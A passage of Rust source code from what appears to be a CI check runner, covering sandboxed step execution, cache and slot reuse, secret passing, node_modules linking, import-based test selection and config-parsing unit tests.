        Ok(Caches { setup: own.join("setup"), home: own.join("home"), home_at: home, own: Some(own) })
    }

    /// A slot's folder, as the last job left it, is this job's to reuse only if that job was this
    /// task's (its own state) or a green shard of the whole suite (the line's); else it is laid out
    /// anew, its `keep` folders copied from the line's. Who left it is written beside the folder,
    /// where no step writes, with what AVP laid there: a step can rewrite the files, not these.
    fn claim_slot(&self, dir: &Path, left_by: &Path, name: &str, keep: &[String]) -> Result<()> {
        let last = fs::read_to_string(left_by).unwrap_or_default();
        if !(last == LINE || (!of_the_line(name) && last == name)) {
            if dir.exists() {
                remove_all(dir)?;
            }
            for what in ["laid", "linked"] {
                let _ = fs::remove_file(beside(dir, what));
            }
            for k in keep.iter().filter(|k| safe_path(k)) {
                if let Err(e) = clone_dir(&self.cache.join("keep").join(k), &dir.join(k)) {
                    eprintln!("{name}: the line's {k} not copied, the job builds it again: {e:#}");
                    let _ = remove_all(&dir.join(k));
                }
            }
        }
        fs::write(left_by, name)?;
        Ok(())
    }

    /// After a sandboxed job, its container gone: a green shard of the whole suite gives the line its
    /// caches (its setup, its home, the slot's `keep` folders) and leaves the slot as the line's; a
    /// red or cut one's go. A task's stay its own. A copy or a slot past the disk limit goes too: a
    /// job that filled its disk leaves the worker's as it found it, for the next one.
    fn settle(&self, s: &Settle) {
        let Some(own) = &s.caches.own else { return };
        let mut used = OWN_IN_USE.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(n) = used.get_mut(own) {
            *n -= 1;
            if *n == 0 {
                used.remove(own);
            }
        }
        let max = self.sandbox.as_ref().and_then(|sb| sb.limits.disk.as_deref()).and_then(bytes);
        if of_the_line(&s.name) {
            if s.green {
                let mut promoted = true;
                for sub in ["setup", "home"] {
                    promoted &= replace_dir(&own.join(sub), &self.cache.join(sub), false).inspect_err(|e| eprintln!("{}: the line's {sub} cache not saved: {e:#}", s.name)).is_ok();
                }
                for k in s.keep.iter().filter(|k| safe_path(k)) {
                    promoted &= replace_dir(&s.slot.join(k), &self.cache.join("keep").join(k), true).inspect_err(|e| eprintln!("{}: the line's {k} not saved: {e:#}", s.name)).is_ok();
                }
                if promoted {
                    let _ = fs::write(&s.left_by, LINE);
                }
            }
            let _ = remove_all(own);
        } else if max.is_some_and(|m| size_of(own) > m) {
            let _ = remove_all(own);
        }
        if max.is_some_and(|m| size_of(&s.slot) > m) {
            let _ = remove_all(&s.slot);
            for f in [s.left_by.clone(), beside(&s.slot, "laid"), beside(&s.slot, "linked")] {
                let _ = fs::remove_file(f);
            }
        }
    }

    /// On a worker: the secrets come with the job, never from this machine.
    pub fn with_secrets(mut self, sent: BTreeMap<String, String>) -> Self {
        self.secrets = Given::Sent(sent);
        self
    }

    /// Keeps a step's log, and what its `artifacts` name, green or red: a failure to keep them is the
    /// server's to log, never a red step.
    fn keep(&self, step: &Step, log: Log, dir: &Path, artifacts: &[String], budget: &mut u64, jail: Option<&Jail>, reads: Option<crate::registry::StepReads>) {
        let key = kept_key(step);
        let out = self.kept.dir.join(format!("{key}.tar.gz"));
        // The worker packs on the machine, where a link leads anywhere: what the step left running
        // is frozen meanwhile, or it could swap a folder for a link between the look and `tar`.
        let packed = (!artifacts.is_empty()).then(|| fs::create_dir_all(&self.kept.dir).map(|_| match jail {
            Some(j) => j.frozen(|| pack(dir, artifacts, budget, &out)),
            None => pack(dir, artifacts, budget, &out),
        }));
        let artifacts = match packed {
            Some(Ok(a)) => Some(a),
            Some(Err(e)) => Some(Artifacts { error: Some(e.to_string()), ..Default::default() }),
            None => None,
        };
        let from = artifacts.as_ref().filter(|a| a.packed > 0).map(|_| out.as_path());
        if let Err(e) = self.kept.put(&key, &KeptStep { log: Some(log), artifacts, pack: None, reads }, from) {
            eprintln!("{}: log not kept: {e:#}", step.name);
        }
    }

    /// Runs the setup once per fingerprint and returns the dir holding its products.
    fn setup(&self, objects: &Objects, tree: &Tree, cfg: &CheckConfig, caches: &Caches, deadline: Option<Instant>) -> Result<Option<PathBuf>> {
        let Some(setup) = &cfg.setup else { return Ok(None) };
        let started = Instant::now();
        let _one_at_a_time = SETUP_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let dir = caches.setup.clone();
        let stamp = dir.join(".avp-setup");
        let mut subset = Tree::new();
        for k in &cfg.setup_keys {
            if let Some(e) = tree.get(k) {
                subset.insert(k.clone(), e.clone());
            }
        }
        // Workspace manifests (pnpm) need every package.json: include them all, they are small.
        for (p, e) in tree {
            if p.ends_with("package.json") || p.ends_with("pnpm-workspace.yaml") || p.ends_with(".npmrc") {
                subset.insert(p.clone(), e.clone());
            }
        }
        let fp = fingerprint(&subset, setup);
        if fs::read_to_string(&stamp).ok().as_deref() == Some(fp.as_str()) {
            return Ok(Some(dir));
        }
        materialize(objects, &subset, &dir, &cfg.setup_links)?;
        // Shared by every candidate of the repo (in a sandbox, of the task): never stopped halfway.
        // An install runs what the packages say (their scripts): in the sandbox too, with only the
        // cache mounted.
        let jail = self.jail(cfg, &[&dir], caches, &dir, deadline)?;
        let step = run(&dir, setup, &AtomicBool::new(false), jail.as_ref());
        drop(jail);
        anyhow::ensure!(step.exit == 0, "setup failed ({}):\n{}", step.exit, step.output);
        fs::write(&stamp, fp)?;
        PREP.with(|p| p.set(Prep { setup_s: started.elapsed().as_secs_f64(), setup_ran: true, ..p.get() }));
        Ok(Some(dir))
    }

    /// Lays the candidate out and runs the steps. `name` (the task's id, or a shard of the whole
    /// suite) is what a newer tree stops; `files` are the task's paths (for `{files}`).
    pub fn check(&self, objects: &Objects, tree: &Tree, tree_hash: &str, name: &str, files: &[String], steps_override: Option<&str>, part: Option<&Part>) -> Result<(Vec<Step>, PathBuf)> {
        // Registered before waiting for a slot: a newer tree of the same task can stop it there too.
        let cancel = Arc::new(AtomicBool::new(false));
        IN_FLIGHT.lock().unwrap_or_else(|e| e.into_inner()).push((name.to_string(), tree_hash.to_string(), cancel.clone()));
        let out = self.check_steps(objects, tree, name, files, steps_override, part, &cancel);
        set_phase(name, None);
        IN_FLIGHT.lock().unwrap_or_else(|e| e.into_inner()).retain(|(_, _, f)| !Arc::ptr_eq(f, &cancel));
        out
    }

    fn check_steps(&self, objects: &Objects, tree: &Tree, name: &str, files: &[String], steps_override: Option<&str>, part: Option<&Part>, cancel: &AtomicBool) -> Result<(Vec<Step>, PathBuf)> {
        let queued = Instant::now();
        let (waiting, running) = local();
        if waiting + running >= check_slots() {
            set_phase(name, Some(format!("waiting for a machine ({} ahead)", waiting + running + 1 - check_slots())));
        }
        let slot = Slot::take(name);
        let taken = Instant::now();
        set_phase(name, Some("preparing (laying out the candidate, installing the dependencies)".into()));
        PREP.with(|p| p.set(Prep { slot_s: (taken - queued).as_secs_f64(), ..Prep::default() }));
        let cfg = read_config(tree, objects)?.check;
        self.one_repo()?;
        // The job's time, from its slot, when a sandbox bounds it.
        let deadline = self.sandbox.as_ref().and_then(|s| s.limits.timeout_s).map(|t| taken + Duration::from_secs(t));
        // One folder per slot, reused: the disk holds as many candidates as run at once. Folders
        // of the AVP that named them after their task go.
        let dir = self.work.join(format!("slot-{}", slot.0));
        let caches = self.caches(name)?;
        let mut settle = Settle { ws: self, caches, name: name.to_string(), slot: dir.clone(), left_by: self.work.join(format!("slot-{}.left-by", slot.0)), keep: cfg.keep.clone(), green: false };
        let caches = &settle.caches;
        let setup_dir = self.setup(objects, tree, &cfg, caches, deadline)?;
        for old in fs::read_dir(&self.work).into_iter().flatten().flatten() {
            if !old.file_name().to_string_lossy().starts_with("slot-") {
                let _ = remove_all(&old.path());
            }
        }
        if self.sandbox.is_some() {
            fs::create_dir_all(&self.work)?;
            self.claim_slot(&dir, &settle.left_by, name, &cfg.keep)?;
        }
        // The setup's links stay from one candidate to the next only while they point into the
        // same setup, at the same place (in a sandbox, the job's own copy of it): a dependency it
        // gained since must be there.
        let linked = beside(&dir, "linked");
        let setup_fp = setup_dir.as_ref().and_then(|s| fs::read_to_string(s.join(".avp-setup")).ok().map(|fp| format!("{}\n{fp}", s.display()))).unwrap_or_default();
        let same_setup = fs::read_to_string(&linked).ok().as_deref() == Some(setup_fp.as_str());
        let mut keep = cfg.keep.clone();
        if same_setup {
            keep.extend(cfg.setup_links.iter().cloned());
        }
        materialize(objects, tree, &dir, &keep)?;
        if let Some(setup_dir) = &setup_dir {
            for link in &cfg.setup_links {
                if link == "node_modules" {
                    // Root and every workspace package: entry by entry, so a link to a workspace
                    // package points at the candidate's own sources, not the setup skeleton's.
                    let mut pkgs: Vec<PathBuf> = vec![PathBuf::new()];
                    for (p, _) in tree.iter().filter(|(p, _)| p.ends_with("/package.json")) {
                        pkgs.push(Path::new(p).parent().unwrap().to_path_buf());
                    }
                    for pkg in pkgs {
                        link_node_modules(setup_dir, &dir, &pkg)?;
                    }
                    continue;
                }
                let src = setup_dir.join(link);
                let dst = dir.join(link);
                if src.exists() && !dst.exists() {
                    #[cfg(unix)]
                    std::os::unix::fs::symlink(&src, &dst)?;
                }
            }
        }
        fs::write(&linked, &setup_fp)?;
        // pnpm 11 reinstalls `node_modules` before `pnpm <command>` when the directory looks foreign
        // (it is a link into the setup cache). Only pnpm over such a link needs that turned off, and
        // only there does the proof's copy of `.npmrc` and `pnpm-workspace.yaml` say so: another
        // project's folder holds its own files and nothing else.
        let pnpm = setup_dir.is_some() && cfg.setup_links.iter().any(|l| l == "node_modules") && tree.contains_key("pnpm-lock.yaml");
        if pnpm {
            let npmrc = dir.join(".npmrc");
            let mut text = tree.get(".npmrc").and_then(|e| objects.get(&e.blob).ok()).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
            if !text.contains("verify-deps-before-run") {
                if !text.is_empty() && !text.ends_with('\n') {
                    text.push('\n');
                }
                text.push_str("verify-deps-before-run=false\n");
                let _ = fs::remove_file(&npmrc);
                fs::write(&npmrc, text)?;
            }
            // pnpm 11 reads its settings from pnpm-workspace.yaml, and only there.
            let ws = dir.join("pnpm-workspace.yaml");
            let mut text = tree.get("pnpm-workspace.yaml").and_then(|e| objects.get(&e.blob).ok()).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
            if !text.contains("verifyDepsBeforeRun") {
                if !text.is_empty() && !text.ends_with('\n') {
                    text.push('\n');
                }
                text.push_str("verifyDepsBeforeRun: false\n");
                let _ = fs::remove_file(&ws);
                fs::write(&ws, text)?;
            }
        }
        PREP.with(|p| p.set(Prep { prep_s: taken.elapsed().as_secs_f64(), ..p.get() }));
        let mut code: Vec<&str> = files.iter().map(String::as_str).filter(|f| is_code(f) && tree.contains_key(*f)).collect();
        // A test that reads a touched file by its name (a stylesheet, a fixture, a migration) is
        // related to it though no import says so: it goes to the steps that take {files} too.
        let named = tests_naming(objects, tree, files);
        for t in &named {
            if !code.contains(&t.as_str()) {
                code.push(t.as_str());
            }
        }
        // Every file the task leaves in the tree, code or not: a security scan must see the
        // Dockerfiles, workflows and charts a typecheck has no use for.
        let mut all: Vec<&str> = files.iter().map(String::as_str).filter(|f| tree.contains_key(*f)).collect();
        // The tests a red full suite named lately, in the task's packages: as if touched.
        // Ambiguous (two packages print the same relative path): both run, running more is safe.
        for t in part.iter().flat_map(|p| &p.also_files).flat_map(|t| in_tree(tree, t)) {
            if !code.contains(&t) {
                code.push(t);
            }
            if !all.contains(&t) {
                all.push(t);
            }
        }
        // A test file the task writes runs, however long it never failed: the change may be what breaks it.
        // Ambiguous: left in, skipping a file nobody can name for sure could skip the wrong one.
        let skipped: Vec<&str> = part.iter().flat_map(|p| &p.skip_files).filter_map(|f| match in_tree(tree, f)[..] { [one] => Some(one), _ => None }).filter(|f| !code.contains(f) && !all.contains(f)).collect();
        let mut out = Vec::new();
        let steps = steps_of(&cfg, steps_override, part);
        let named: BTreeSet<String> = steps.iter().flat_map(|s| s.secrets.iter().cloned()).collect();
        let values = match &self.secrets {
            Given::Store(data, repo) => crate::seam::secret_values(data, repo, &named)?,
            Given::Sent(sent) => sent.iter().filter(|(n, _)| named.contains(*n)).map(|(n, v)| (n.clone(), v.clone())).collect(),
        };
        let shard = part.and_then(|p| p.shard.clone()).unwrap_or_else(|| "1/1".into());
        let mut env: Vec<(OsString, OsString)> = part.iter().flat_map(|p| &p.env).map(|(k, v)| (k.into(), v.into())).collect();
        let mut todo = Vec::new();
        for s in steps {
            let wanted = if s.run.contains("{all_files}") { &all } else { &code };
            if s.needs_files && wanted.is_empty() {
                continue;
            }
            // The registry's stale tests (`registry = "on"`): none, and the step has nothing to run.
            // In `impact` they come beside the step's own tests: it runs anyway.
            let stale = part.and_then(|p| p.stale.get(&s.name));
            let cmd = s.run.replace("{files}", &code.join(" ")).replace("{all_files}", &all.join(" ")).replace("{skip_files}", &skipped.join(" ")).replace("{stale_tests}", &stale.map(|t| t.join(" ")).unwrap_or_default()).replace("{stale_cargo}", &stale.map(|t| crate::registry_cargo::selection(t, &dir)).unwrap_or_default()).replace("{shard}", &shard);
            todo.push((s.name, cmd, s.secrets, s.artifacts, s.registry != RegistryMode::Impact && stale.is_some_and(|t| t.is_empty())));
        }
        // The services, once there is a step to run: a shard of the whole suite says which it
        // needs, every other check gets them all. Stopped at the end of this function, whatever ends it.
        let services: Vec<&Service> = cfg.services.iter().filter(|s| part.and_then(|p| p.services.as_ref()).is_none_or(|names| names.contains(&s.name))).collect();
        let folder = self.work.join(format!("slot-{}.services", slot.0));
        // Where each step's runner says what its tests read (the verdict registry), beside the
        // candidate and not in it: a scanner of the whole tree must not find Node's adapter there.
        let reads_root = self.work.join(format!("slot-{}.reads", slot.0));
        let adapter = reads_root.join("node.cjs");
        let _ = remove_all(&reads_root);
        fs::create_dir_all(&reads_root)?;
        fs::write(&adapter, crate::registry::NODE_ADAPTER)?;
        let up_services = todo.iter().any(|t| !t.4) && !services.is_empty();
        // In a sandbox: the job's folder, the services' data, and the setup its links point into.
        let jail = if todo.iter().all(|t| t.4) || self.sandbox.is_none() {
            None
        } else {
            let mut mounts = vec![dir.as_path(), reads_root.as_path()];
            if up_services {
                fs::create_dir_all(&folder)?;
                mounts.push(&folder);
            }
            mounts.extend(setup_dir.as_deref());
            match self.jail(&cfg, &mounts, caches, &dir, deadline) {
                Ok(jail) => jail,
                Err(e) => return Ok((vec![Step { name: "sandbox".into(), command: String::new(), exit: 1, seconds: taken.elapsed().as_secs_f64(), output: format!("{e:#}") }], dir)),
            }
        };
        let _up = if !up_services {
            None
        } else {
            match Up::start(&services, &dir, &folder, &env, cancel, jail.as_ref()) {
                Ok(up) => {
                    env.extend(up.env.iter().cloned());
                    Some(up)
                }
                Err(step) => return Ok((vec![step], dir)),
            }
        };
        let mut budget = ARTIFACTS_MAX;
        let name_of_check = name;
        for (i, (name, cmd, secrets, artifacts, fresh)) in todo.into_iter().enumerate() {
            if fresh {
                out.push(Step { name, command: cmd, exit: 0, seconds: 0.0, output: "registry: every test of this step has a green verdict on what it reads here: none ran\n".into() });
                continue;
            }
            if cancel.load(Ordering::Relaxed) {
                out.push(Step { name, command: cmd, exit: CANCELLED, seconds: 0.0, output: "cancelled: the task's files changed, a newer tree is being proven".into() });
                break;
            }
            // A step without a secret it names would fail far from the cause, or skip the tests
            // that need it and pass: it says what is missing instead.
            if let Some(n) = secrets.iter().find(|n| !values.contains_key(*n)) {
                let output = match refused_secret(n) {
                    Some(why) => format!("{n} never reaches a step ({why}): take it out of avp.toml's secrets"),
                    None => format!("the secret {n} this step names is not set for this repo: a person sets it with `avp secret set {n}` (the value on stdin), `avp secret list` shows those set"),
                };
                out.push(Step { name, command: cmd, exit: 1, seconds: 0.0, output });
                break;
            }
            let given: Vec<(OsString, OsString)> = secrets.iter().map(|n| (OsString::from(n), OsString::from(&values[n]))).collect();
            set_phase(name_of_check, Some(format!("running step {name}")));
            let reads = reads_root.join(i.to_string());
            fs::create_dir_all(&reads)?;
            let mut env = env.clone();
            env.extend([("AVP_READS", reads.as_path()), ("AVP_READS_ROOT", dir.as_path()), ("AVP_READS_NODE", adapter.as_path())].map(|(k, v)| (OsString::from(k), v.as_os_str().to_os_string())));
            let (mut step, log) = run_with(&dir, &cmd, cancel, &env, &given, None, jail.as_ref());
            step.name = name;
            if step.exit != CANCELLED {
                // A runner that wrote nothing into AVP_READS may be cargo's: its output and the
                // dep-info beside each test binary say what each read.
                let reads = crate::registry::collect(&reads, &dir).or_else(|| crate::registry_cargo::reads(log.lines.iter().map(|(_, l)| l.as_str()), &dir));
                self.keep(&step, log, &dir, &artifacts, &mut budget, jail.as_ref(), reads);
            }
            let failed = step.exit != 0;
            out.push(step);
            if failed {
                break;
            }
        }
        settle.green = out.iter().all(|s| s.exit == 0);
        Ok((out, dir))
    }
}

/// Repository-relative files `source` imports, resolved the way TypeScript and Node do for the
/// common cases. Cheap and deterministic; a package name resolves to nothing.
pub fn imports_of(file: &str, source: &str, exists: &dyn Fn(&str) -> bool) -> Vec<String> {
    if !is_code(file) {
        return vec![];
    }
    let specs = [
        r#"\bimport\s+(?:type\s+)?(?:[\w*{}\s,$]+\s+from\s+)?["']([^"']+)["']"#,
        r#"\bexport\s+(?:type\s+)?[\w*{}\s,$]*\s+from\s+["']([^"']+)["']"#,
        r#"\brequire\(\s*["']([^"']+)["']\s*\)"#,
        r#"\bimport\(\s*["']([^"']+)["']\s*\)"#,
    ];
    let exts = [".ts", ".tsx", ".d.ts", ".js", ".jsx", ".mjs", ".cjs", ".mts", ".cts"];
    let dir = Path::new(file).parent().map(|p| p.to_string_lossy().to_string()).unwrap_or_default();
    let mut out = BTreeSet::new();
    for re in specs {
        for c in Regex::new(re).unwrap().captures_iter(source) {
            let spec = &c[1];
            if !(spec.starts_with("./") || spec.starts_with("../")) {
                continue;
            }
            let base = normalize(&format!("{}/{}", dir, spec));
            let stem = Regex::new(r"\.(?:js|jsx|mjs|cjs)$").unwrap().replace(&base, "").to_string();
            let mut candidates = vec![base.clone()];
            for e in exts {
                candidates.push(format!("{stem}{e}"));
            }
            for e in exts {
                candidates.push(format!("{base}/index{e}"));
            }
            if let Some(hit) = candidates.into_iter().find(|c| exists(c)) {
                out.insert(hit);
            }
        }
    }
    out.into_iter().collect()
}

fn normalize(p: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for seg in p.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            s => parts.push(s),
        }
    }
    parts.join("/")
}

/// How many test files reach one of `files` through their imports, at any depth, plus the tests
/// that name one of them: what a step's `split` divides. An estimate (an alias or a package name
/// resolves to nothing), used to size the jobs, never to choose the tests.
pub fn related_tests(objects: &Objects, tree: &Tree, files: &[String]) -> usize {
    let test = Regex::new(r"(^|/)(test_[^/]+\.py|[^/]+[._](test|spec)\.[cm]?[jt]sx?|[^/]+_test\.(go|py)|[^/]+[._]test\.py)$").unwrap();
    let exists = |p: &str| tree.contains_key(p);
    // Who imports whom, read once per blob: the same files come back in every proof.
    static IMPORTS: Mutex<Option<HashMap<(String, Hash), Vec<String>>>> = Mutex::new(None);
    let mut importers: HashMap<String, Vec<String>> = HashMap::new();
    {
        let mut cache = IMPORTS.lock().unwrap_or_else(|e| e.into_inner());
        let cache = cache.get_or_insert_with(HashMap::new);
        if cache.len() > 200_000 {
            cache.clear();
        }
        for (path, entry) in tree.iter().filter(|(p, _)| is_code(p)) {
            let imports = cache
                .entry((path.clone(), entry.blob.clone()))
                .or_insert_with(|| objects.get(&entry.blob).map(|b| imports_of(path, &String::from_utf8_lossy(&b), &exists)).unwrap_or_default());
            for i in imports.iter() {
                importers.entry(i.clone()).or_default().push(path.clone());
            }
        }
    }
    let mut seen: BTreeSet<String> = files.iter().filter(|f| is_code(f)).cloned().collect();
    let mut todo: Vec<String> = seen.iter().cloned().collect();
    while let Some(f) = todo.pop() {
        for i in importers.get(&f).into_iter().flatten() {
            if seen.insert(i.clone()) {
                todo.push(i.clone());
            }
        }
    }
    seen.extend(tests_naming(objects, tree, files));
    seen.iter().filter(|p| test.is_match(p)).count()
}

/// Which files among `candidates` touch `targets` by import, either way, one hop.
pub fn import_neighbors(objects: &Objects, tree: &Tree, targets: &BTreeSet<String>, candidates: &BTreeSet<String>) -> BTreeSet<String> {
    let exists = |p: &str| tree.contains_key(p);
    let mut cache: HashMap<String, Vec<String>> = HashMap::new();
    let mut imports = |p: &str| -> Vec<String> {
        if let Some(v) = cache.get(p) {
            return v.clone();
        }
        let v = tree.get(p).and_then(|e| objects.get(&e.blob).ok()).map(|b| imports_of(p, &String::from_utf8_lossy(&b), &exists)).unwrap_or_default();
        cache.insert(p.to_string(), v.clone());
        v
    };
    let target_imports: BTreeSet<String> = targets.iter().flat_map(|t| imports(t)).collect();
    let mut out = BTreeSet::new();
    for c in candidates {
        if target_imports.contains(c) || imports(c).iter().any(|i| targets.contains(i)) {
            out.insert(c.clone());
        }
    }
    out
}


/// Links `setup/<pkg>/node_modules/*` into `candidate/<pkg>/node_modules/*`. An entry that is a
/// symlink to a workspace package (a path under the setup dir but outside any `node_modules`)
/// is recreated to point at the same path under the candidate. Scoped dirs (`@x`) go one level
/// deeper. Everything else links to the setup's entry.
fn link_node_modules(setup: &Path, candidate: &Path, pkg: &Path) -> Result<()> {
    let src_root = setup.join(pkg).join("node_modules");
    if !src_root.is_dir() {
        return Ok(());
    }
    let dst_root = candidate.join(pkg).join("node_modules");
    if dst_root.exists() {
        return Ok(());
    }
    fs::create_dir_all(&dst_root)?;
    let setup_real = fs::canonicalize(setup)?;
    let mut stack = vec![(src_root.clone(), dst_root.clone())];
    while let Some((src_dir, dst_dir)) = stack.pop() {
        for entry in fs::read_dir(&src_dir)? {
            let entry = entry?;
            let name = entry.file_name();
            let src = entry.path();
            let dst = dst_dir.join(&name);
            let is_scope = name.to_string_lossy().starts_with('@') && src.is_dir() && !entry.file_type()?.is_symlink();
            if is_scope {
                fs::create_dir_all(&dst)?;
                stack.push((src, dst));
                continue;
            }
            if entry.file_type()?.is_symlink() {
                if let Ok(real) = fs::canonicalize(&src) {
                    if let Ok(rel) = real.strip_prefix(&setup_real) {
                        let inside_modules = rel.components().any(|c| c.as_os_str() == "node_modules");
                        if !inside_modules {
                            #[cfg(unix)]
                            std::os::unix::fs::symlink(candidate.join(rel), &dst)?;
                            continue;
                        }
                    }
                }
            }
            #[cfg(unix)]
            std::os::unix::fs::symlink(&src, &dst)?;
        }
    }
    Ok(())
}

/// The paths of the tree a test runner's path stands for. Runners print a file relative to where
/// they run: vitest in apps/daemon says `test/x.test.ts`, which the ledger of test files keeps as is,
/// so on a monorepo every file it named was missing from the tree and auto_skip left nothing out
/// (Murmell, 21/11/2026). The path itself when the tree has it, else every file that ends with it.
fn in_tree<'t>(tree: &'t Tree, path: &str) -> Vec<&'t str> {
    if let Some((p, _)) = tree.get_key_value(path) {
        return vec![p.as_str()];
    }
    let tail = format!("/{path}");
    tree.keys().filter(|p| p.ends_with(&tail)).map(String::as_str).collect()
}

#[cfg(test)]
mod tests {
    #[test]
    fn a_runner_path_finds_its_file_in_the_tree() {
        let e = |b: &str| Entry { blob: b.into(), mode: 0o100644 };
        let tree: Tree = [("apps/daemon/test/slow.test.ts", "a"), ("apps/web/src/index.test.ts", "b"), ("apps/cli/src/index.test.ts", "c")].into_iter().map(|(p, b)| (p.to_string(), e(b))).collect();
        assert_eq!(in_tree(&tree, "apps/daemon/test/slow.test.ts"), ["apps/daemon/test/slow.test.ts"]);
        assert_eq!(in_tree(&tree, "test/slow.test.ts"), ["apps/daemon/test/slow.test.ts"], "relative to its package");
        assert_eq!(in_tree(&tree, "src/index.test.ts").len(), 2, "two packages print the same path");
        assert!(in_tree(&tree, "est/slow.test.ts").is_empty(), "a whole path component, not a tail of one");
    }


    #[test]
    fn a_proof_keeps_its_slowest_parts_timing() {
        note_part("task_t", "tree1", 2.0, &Prep { slot_s: 1.0, prep_s: 5.0, setup_s: 0.0, setup_ran: false });
        note_part("task_t", "tree1", 0.5, &Prep { slot_s: 0.0, prep_s: 40.0, setup_s: 33.0, setup_ran: true });
        note_part("task_t", "tree2", 9.0, &Prep::default());
        let t = take_timing("task_t", "tree1").unwrap();
        assert_eq!((t.wait_s, t.prep_s, t.setup_s, t.setup_ran), (3.0, 40.0, 33.0, true), "the slowest part's figures, the slot counted as waiting");
        assert!(take_timing("task_t", "tree1").is_none(), "taken once: the proof keeps it");
        assert_eq!(take_timing("task_t", "tree2").unwrap().wait_s, 9.0, "another tree's proof keeps its own");
    }
    use super::*;

    /// The count `set_check_slots` gives holds whatever AVP_CHECK_SLOTS says, and raising it lets a
    /// check that waits for a slot go at once. No other test of this binary takes a slot.
    #[test]
    fn the_slots_set_hold_over_the_environment() {
        set_check_slots(1);
        let first = Slot::take("first");
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || tx.send(Slot::take("second").0).unwrap());
        assert!(rx.recv_timeout(Duration::from_millis(300)).is_err(), "one slot, and it is taken");
        set_check_slots(2);
        assert_eq!(rx.recv_timeout(Duration::from_secs(60)).unwrap(), 1, "the second slot");
        drop(first);
    }

    /// A service is a container or a command, ready on a command or a port, said plainly when it is
    /// neither, both, or ready on a port it does not have.
    #[test]
    fn a_service_is_a_container_or_a_command() {
        let parse = |toml: &str| toml::from_str::<AvpConfig>(&format!("[[check.services]]\n{toml}")).map(|c| c.check.services.into_iter().next().unwrap()).map_err(|e| e.to_string());
        let db = parse("name = \"db\"\nimage = \"postgres:16\"\nports = [\"5432:5432\", 6432]\nready = 5432\nenv = { POSTGRES_PASSWORD = \"avp\", PGPORT = 5432 }").unwrap();
        assert_eq!(db.kind, ServiceKind::Image { image: "postgres:16".into(), ports: vec![5432, 6432] });
        assert_eq!((db.ready, db.ready_s), (Some(Ready::Port(5432)), 60));
        assert_eq!(db.env, [("PGPORT".to_string(), "5432".to_string()), ("POSTGRES_PASSWORD".into(), "avp".into())]);
        let cache = parse("name = \"cache\"\nrun = \"redis-server --port {port} --dir {data}\"\nready = \"redis-cli -p {port} ping\"\nready_s = 5").unwrap();
        assert_eq!((cache.kind, cache.ready, cache.ready_s), (ServiceKind::Run("redis-server --port {port} --dir {data}".into()), Some(Ready::Command("redis-cli -p {port} ping".into())), 5));
        for (toml, said) in [
            ("name = \"db\"", "needs `image`"),
            ("name = \"db\"\nimage = \"p\"\nrun = \"r\"", "not both"),
            ("name = \"db\"\nrun = \"r\"\nports = [5432]", "`ports` is for an image"),
            ("name = \"db\"\nrun = \"r\"\nready = 5432", "leave `ready` out"),
            ("name = \"db\"\nimage = \"p\"\nports = [5432]\nready = 6379", "none of its ports"),
            ("name = \"my db\"\nimage = \"p\"", "letters, digits"),
        ] {
            let e = parse(toml).unwrap_err();
            assert!(e.contains(said), "{toml}: {e}");
        }
    }

    /// `[git]`: off unless it names a branch to follow or pull requests to take, and `pull_requests`
    /// is a yes, a no or "land", said plainly when it is something else.
    #[test]
    fn git_says_what_the_server_takes_in() {
        let git = |toml: &str| toml::from_str::<AvpConfig>(toml).map(|c| c.git).map_err(|e| e.to_string());
        let off = git("").unwrap();
        assert_eq!((off.follow, off.pull_requests), (None, PullRequests::Off));
        let on = git("[git]\nremote = \"https://github.com/acme/shop\"\nfollow = \"main\"\npull_requests = true\nevery = 30").unwrap();
        assert_eq!((on.remote.as_deref(), on.follow.as_deref(), on.pull_requests, on.every), (Some("https://github.com/acme/shop"), Some("main"), PullRequests::Tasks, Some(30)));
        assert_eq!(git("[git]\npull_requests = \"land\"").unwrap().pull_requests, PullRequests::Land);
        assert_eq!(git("[git]\npull_requests = false").unwrap().pull_requests, PullRequests::Off);
        assert!(git("[git]\npull_requests = \"merge\"").unwrap_err().contains("true, false or \"land\""));
    }

    /// A key avp.toml does not know is refused, not ignored: `[[steps]]` for `[[check.steps]]`
    /// would land every change unproven.
    #[test]
    fn an_unknown_key_in_avp_toml_is_refused() {
        let read = |toml: &str| toml::from_str::<AvpConfig>(toml).map(|_| ()).map_err(|e| e.to_string());
        assert!(read("[[steps]]\nname = \"ok\"\nrun = \"echo ok\"\n").unwrap_err().contains("unknown field `steps`"));
        assert!(read("[check]\nstep = []\n").unwrap_err().contains("unknown field `step`"));
        assert!(read("[[check.steps]]\nname = \"t\"\nrun = \"x\"\nneeds_file = true\n").unwrap_err().contains("unknown field `needs_file`"));
        read("[check]\n[[check.steps]]\nname = \"t\"\nrun = \"x\"\nneeds_files = true\n").unwrap();
    }

    /// A shard with a matrix runs once per combination, named after its values, which its steps
    /// read as MATRIX_<KEY>; `full` is the one shard when there are none.
    #[test]
    fn a_matrix_is_one_shard_per_combination() {
        let cfg: AvpConfig = toml::from_str("[[check.services]]\nname = \"db\"\nrun = \"r\"\n[[check.full_shards]]\nname = \"web\"\nrun = \"npm test\"\nservices = [\"db\"]\nmatrix = { node = [20, \"22\"], os-name = [\"linux\"] }\n[[check.full_shards]]\nname = \"lint\"\nrun = \"npm run lint\"\nservices = []\n").unwrap();
        cfg.check.validate().unwrap();
        let shards = cfg.check.shards();
        let env = |pairs: &[(&str, &str)]| pairs.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect::<Vec<_>>();
        assert_eq!(shards.iter().map(|s| s.name.as_str()).collect::<Vec<_>>(), ["web (node 20, os-name linux)", "web (node 22, os-name linux)", "lint"]);
        assert_eq!(shards[1].env, env(&[("MATRIX_NODE", "22"), ("MATRIX_OS_NAME", "linux")]));
        assert_eq!((shards[1].services.clone(), shards[2].services.clone(), shards[2].env.clone()), (Some(vec!["db".to_string()]), Some(vec![]), vec![]));
        let full: AvpConfig = toml::from_str("[check]\nfull = \"make test\"\n").unwrap();
        assert_eq!(full.check.shards(), [Shard { name: "full".into(), run: "make test".into(), env: vec![], services: None, secrets: vec![], artifacts: vec![], retry: None, inputs: vec![], reuse: Reuse::Off, reuse_hours: REUSE_HOURS, whole_when: vec![], registry: RegistryMode::Off }]);
